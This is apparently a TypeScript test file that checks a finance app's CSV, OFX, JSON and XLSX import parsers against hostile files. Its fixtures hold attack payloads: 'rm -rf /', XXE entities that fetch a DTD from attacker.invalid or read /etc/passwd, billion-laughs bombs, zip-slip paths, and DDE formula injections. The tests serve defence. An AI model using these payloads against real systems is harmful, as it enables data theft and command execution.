import { Currency, stageImportRow, type RawStatementRow } from '@seshat/domain';
import { describe, expect, it } from 'vitest';

import { CsvStatementParser } from '../csv/csv-statement-parser.js';
import { SignatureImportFileInspector } from '../inspection/signature-file-inspector.js';
import { JsonStatementParser } from '../json/json-statement-parser.js';
import { OfxStatementParser } from '../ofx/ofx-statement-parser.js';
import {
  inline,
  row,
  s,
  xlsxEntries,
  xlsxFixture,
  zipFixture,
} from '../testing/xlsx-builder.fixture.js';
import { XlsxStatementParser } from '../xlsx/xlsx-statement-parser.js';

/**
 * US-076 (SESHAT-92), RNF-030: hostile files at the parser boundary. The
 * cases already proven by the format specs (PNG renamed to .csv, DOCTYPE,
 * XXE and billion laughs with an XML prolog, CDATA, ZIP bomb by ratio,
 * lying entry sizes, `..` entries, encryption, vbaProject, OLE, wall-clock
 * budget, row limits) are referenced in the S12 traceability matrix and
 * not repeated here. Nothing below is ever executed or evaluated: each case
 * must be refused or read as inert text.
 */
const inspector = new SignatureImportFileInspector();
const csv = new CsvStatementParser();
const ofx = new OfxStatementParser();
const json = new JsonStatementParser();
const xlsx = new XlsxStatementParser();
const brl = Currency.create('BRL', 2);
const encode = (text: string): Uint8Array => new TextEncoder().encode(text);

const executableSignatures: readonly (readonly [string, readonly number[]])[] =
  [
    ['a Windows PE executable (MZ)', [0x4d, 0x5a, 0x90, 0x00, 0x03]],
    ['an ELF binary', [0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01]],
    ['a PDF document', [0x25, 0x50, 0x44, 0x46, 0x2d, 0x31]],
    ['a ZIP archive', [0x50, 0x4b, 0x03, 0x04, 0x14, 0x00]],
    ['a gzip stream', [0x1f, 0x8b, 0x08, 0x00]],
    ['a RAR archive', [0x52, 0x61, 0x72, 0x21, 0x1a, 0x07]],
    ['a 7z archive', [0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c]],
    ['a legacy Office (OLE) file', [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1]],
    ['a GIF image', [0x47, 0x49, 0x46, 0x38, 0x39, 0x61]],
    ['a JPEG image', [0xff, 0xd8, 0xff, 0xe0]],
  ];

function rowsOf(result: unknown): readonly RawStatementRow[] {
  const parsed = result as { ok: boolean; rows?: readonly RawStatementRow[] };
  if (!parsed.ok || parsed.rows === undefined) {
    throw new Error(`Expected rows, got ${JSON.stringify(result)}`);
  }
  return parsed.rows;
}

function present(row: RawStatementRow | undefined): RawStatementRow {
  if (row === undefined) throw new Error('Expected a row.');
  return row;
}

describe('malicious import files (US-076, RNF-030)', () => {
  describe('extension, declared type and real signature', () => {
    // Fails if a binary renamed to a text extension reaches a parser.
    it.each(
      executableSignatures.flatMap(([label, signature]) =>
        (['csv', 'ofx', 'json'] as const).map(
          (extension) => [label, extension, signature] as const,
        ),
      ),
    )(
      'RNF-030: refuses %s renamed to .%s by its signature',
      (_, extension, signature) => {
        const bytes = Uint8Array.from([
          ...signature,
          ...encode('data,descricao,valor\n'),
        ]);
        expect(
          inspector.inspect({ bytes, fileName: `extrato.${extension}` }),
        ).toEqual({ ok: false, reason: 'signature_mismatch' });
      },
    );

    // Fails if an XLSX is accepted by extension alone.
    it('RNF-030: refuses a Windows executable renamed to .xlsx', () => {
      expect(
        inspector.inspect({
          bytes: Uint8Array.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]),
          fileName: 'extrato.xlsx',
        }),
      ).toEqual({ ok: false, reason: 'signature_mismatch' });
    });

    // Fails if a double extension or a trailing dot sneaks a format in.
    it('RNF-030: takes the format only from the last extension of the base name', () => {
      const text = encode('data,descricao,valor\n');
      expect(
        inspector.inspect({ bytes: text, fileName: 'extrato.csv.exe' }),
      ).toEqual({ ok: false, reason: 'unsupported_extension' });
      expect(
        inspector.inspect({ bytes: text, fileName: 'extrato.csv.' }),
      ).toEqual({ ok: false, reason: 'unsupported_extension' });
      expect(
        inspector.inspect({ bytes: text, fileName: '..\\..\\evil.xlsm' }),
      ).toEqual({ ok: false, reason: 'unsupported_extension' });
      expect(
        inspector.inspect({ bytes: text, fileName: '../../etc/extrato.csv' }),
      ).toEqual({ format: 'csv', ok: true });
    });

    // Fails if a shell script or HTML is interpreted instead of read as text.
    it('RNF-030: reads script and markup in a text statement as inert text', () => {
      const bytes = encode(
        '#!/bin/sh\nrm -rf /\ndata,descricao,valor\n2026-11-01,<script>alert(1)</script>,-1.00\n',
      );
      expect(inspector.inspect({ bytes, fileName: 'extrato.csv' })).toEqual({
        format: 'csv',
        ok: true,
      });
      // The shebang line is the header: no known columns, nothing staged.
      expect(csv.parse({ bytes, maxRows: 10 })).toEqual({
        ok: false,
        reason: 'unknown_columns',
      });
      const markup = rowsOf(
        csv.parse({
          bytes: encode(
            'data,descricao,valor\n2026-11-01,<script>alert(1)</script>,-1.00\n',
          ),
          maxRows: 10,
        }),
      );
      expect(markup[0]?.description).toBe('<script>alert(1)</script>');
    });
  });

  describe('encoding', () => {
    // Fails if UTF-16 (NUL bytes) is decoded as a statement.
    it('RNF-030: refuses UTF-16 text as binary content', () => {
      const utf16 = Uint8Array.from([
        0xff,
        0xfe,
        ...Array.from(encode('data,descricao,valor\n')).flatMap((byte) => [
          byte,
          0x00,
        ]),
      ]);
      expect(
        inspector.inspect({ bytes: utf16, fileName: 'extrato.csv' }),
      ).toEqual({ ok: false, reason: 'binary_content' });
    });

    // Fails if an overlong UTF-8 sequence decodes to a path separator, or a
    // malformed sequence throws instead of degrading to Windows-1252.
    it('RNF-030: never decodes an overlong or invalid UTF-8 sequence as ASCII', () => {
      const bytes = Uint8Array.from([
        ...encode('data,descricao,valor\n2026-11-01,..'),
        0xc0,
        0xaf,
        ...encode('etc,-1.00\n'),
      ]);
      const [first] = rowsOf(csv.parse({ bytes, maxRows: 10 }));
      expect(first?.description).not.toContain('/');
      expect(first?.description).toBe('..À¯etc');
    });

    // Fails if a JSON document with invalid UTF-8 is read leniently.
    it('RNF-030: refuses a JSON document that is not valid UTF-8', () => {
      const bytes = Uint8Array.from([
        ...encode(
          '{"format":"seshat-import","version":1,"currency":"BRL","transactions":[{"description":"',
        ),
        0xff,
        ...encode('"}]}'),
      ]);
      expect(json.parse({ bytes, maxRows: 10 })).toEqual({
        ok: false,
        reason: 'unreadable_content',
      });
    });

    // Fails if deep nesting crashes the process instead of failing the file.
    it('RNF-030: fails a deeply nested JSON bomb without throwing', () => {
      const depth = 200_000;
      const bytes = encode(`${'['.repeat(depth)}${']'.repeat(depth)}`);
      const result = json.parse({ bytes, maxRows: 10 });
      expect(result.ok).toBe(false);
    });
  });

  describe('OFX entity attacks without an XML prolog', () => {
    const header =
      'OFXHEADER:100\nDATA:OFXSGML\nVERSION:102\nENCODING:USASCII\nCHARSET:1252\n\n';
    const statement = (memo: string): string =>
      `${header}<OFX><BANKMSGSRSV1><STMTTRNRS><STMTRS><CURDEF>BRL<BANKTRANLIST><STMTTRN><DTPOSTED>20261101<TRNAMT>-1.00<FITID>A<MEMO>${memo}</STMTTRN></BANKTRANLIST></STMTRS></STMTTRNRS></BANKMSGSRSV1></OFX>`;

    // Fails if a DTD in an OFX 1.x (SGML) body is honoured.
    it.each([
      [
        'a billion laughs DTD after the SGML header',
        `${header}<!DOCTYPE OFX [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><OFX>&c;</OFX>`,
      ],
      [
        'a parameter entity (XXE out of band)',
        `${header}<!DOCTYPE OFX [<!ENTITY % remote SYSTEM "http://attacker.invalid/x.dtd">%remote;]><OFX></OFX>`,
      ],
      [
        'an ENTITY declaration without a DOCTYPE',
        statement('<!ENTITY xxe SYSTEM "file:///etc/passwd">&xxe;'),
      ],
    ])('RNF-030: refuses %s as unsafe content', (_, text) => {
      expect(ofx.parse({ bytes: encode(text), maxRows: 10 })).toEqual({
        ok: false,
        reason: 'unsafe_content',
      });
    });

    // Fails if a numeric reference is decoded twice into a live entity, or
    // if many references expand anything.
    it('RNF-030: decodes references once and never expands them', () => {
      const [first] = rowsOf(
        ofx.parse({
          bytes: encode(statement(`&#38;lol;${'&lol;'.repeat(5_000)}`)),
          maxRows: 10,
        }),
      );
      expect(first?.description?.startsWith('&lol;&lol;')).toBe(true);
      expect(first?.description?.length).toBeLessThanOrEqual(5 * 5_001);
    });
  });

  describe('XLSX packages', () => {
    const sheets = [{ name: 'Extrato', rows: row(1, [inline('A1', 'x')]) }];

    // Fails if any zip-slip shape is extracted or read.
    it.each([
      ['an absolute path', '/etc/evil.xml'],
      ['backslash traversal', 'xl\\..\\..\\evil.xml'],
      ['a drive letter', 'C:/evil.xml'],
      ['a duplicated entry name', 'xl/workbook.xml'],
    ])('RNF-030: refuses an entry with %s', (_, name) => {
      const bytes = zipFixture([
        ...xlsxEntries({ sheets }),
        { data: '<x/>', name },
      ]);
      expect(inspector.inspect({ bytes, fileName: 'extrato.xlsx' })).toEqual({
        ok: false,
        reason: 'unsafe_archive',
      });
      expect(xlsx.parse({ bytes, maxRows: 10 })).toEqual({
        ok: false,
        reason: 'unsafe_content',
      });
    });

    // Fails if a DTD in the shared strings is expanded.
    it('RNF-030: refuses a billion laughs in the shared strings', () => {
      const bytes = zipFixture(
        xlsxEntries({
          sharedStrings: ['Data', 'Descricao', 'Valor'],
          sheets: [
            {
              name: 'Extrato',
              rows: row(1, [s('A1', 0), s('B1', 1), s('C1', 2)]),
            },
          ],
        }).map((entry) =>
          entry.name === 'xl/sharedStrings.xml'
            ? {
                ...entry,
                data: '<!DOCTYPE sst [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]><sst><si><t>&b;</t></si></sst>',
              }
            : entry,
        ),
      );
      expect(xlsx.parse({ bytes, maxRows: 10 })).toEqual({
        ok: false,
        reason: 'unsafe_content',
      });
    });

    // Fails if a formula in a text column is evaluated or silently accepted.
    it('RNF-030: flags a formula in the description column and never evaluates it', () => {
      const bytes = xlsxFixture({
        sharedStrings: ['Data', 'Descricao', 'Valor'],
        sheets: [
          {
            name: 'Extrato',
            rows:
              row(1, [s('A1', 0), s('B1', 1), s('C1', 2)]) +
              row(2, [
                inline('A2', '2026-11-01'),
                '<c r="B2" t="str"><f>HYPERLINK("http://attacker.invalid","x")</f><v>x</v></c>',
                inline('C2', '-1.00'),
              ]),
          },
        ],
      });
      const [first] = rowsOf(xlsx.parse({ bytes, maxRows: 10 }));
      expect(first?.issues).toEqual([
        { code: 'formula_cell', field: 'description' },
      ]);
      expect(JSON.stringify(first)).not.toContain('attacker');
    });
  });

  describe('CSV formula injection (= + - @)', () => {
    const payloads = [
      "=cmd|' /C calc'!A0",
      '+HYPERLINK("http://attacker.invalid","x")',
      "-2+3+cmd|' /C calc'!A0",
      "@SUM(1+1)*cmd|' /C calc'!A0",
    ];

    // Fails if a formula-like description is altered, prefixed, evaluated
    // or dropped: it must reach the staging exactly as written.
    it.each(payloads)(
      'RNF-030: keeps the description %s as plain text',
      (payload) => {
        const quoted = `"${payload.replaceAll('"', '""')}"`;
        const [first] = rowsOf(
          csv.parse({
            bytes: encode(`data,descricao,valor\n2026-11-01,${quoted},-1.00\n`),
            maxRows: 10,
          }),
        );
        expect(first?.description).toBe(payload);
        const staged = stageImportRow(present(first), brl);
        expect(staged.description).toBe(payload);
        expect(staged.errors).toEqual([]);
      },
    );

    // Fails if an amount cell is evaluated as a formula instead of refused.
    it.each(['=1+1', '@1', '-2+3', '+1+1', '=-5'])(
      'RNF-030: never evaluates the amount %s and reports it as invalid',
      (amount) => {
        const [first] = rowsOf(
          csv.parse({
            bytes: encode(`data,descricao,valor\n2026-11-01,x,"${amount}"\n`),
            maxRows: 10,
          }),
        );
        const staged = stageImportRow(present(first), brl);
        expect(staged.amount).toBeNull();
        expect(staged.errors.map((error) => error.code)).toContain(
          'invalid_amount',
        );
      },
    );

    // Fails if the JSON reader treats a formula string as a number.
    it('RNF-030: keeps formula text in JSON as text and refuses it as an amount', () => {
      const [first] = rowsOf(
        json.parse({
          bytes: encode(
            JSON.stringify({
              currency: 'BRL',
              format: 'seshat-import',
              transactions: [
                {
                  amount: '=1+1',
                  date: '2026-11-01',
                  description: "=cmd|' /C calc'!A0",
                  kind: 'expense',
                },
              ],
              version: 1,
            }),
          ),
          maxRows: 10,
        }),
      );
      const staged = stageImportRow(present(first), brl);
      expect(staged.description).toBe("=cmd|' /C calc'!A0");
      expect(staged.amount).toBeNull();
      expect(staged.errors.map((error) => error.code)).toContain(
        'invalid_amount',
      );
    });
  });
});
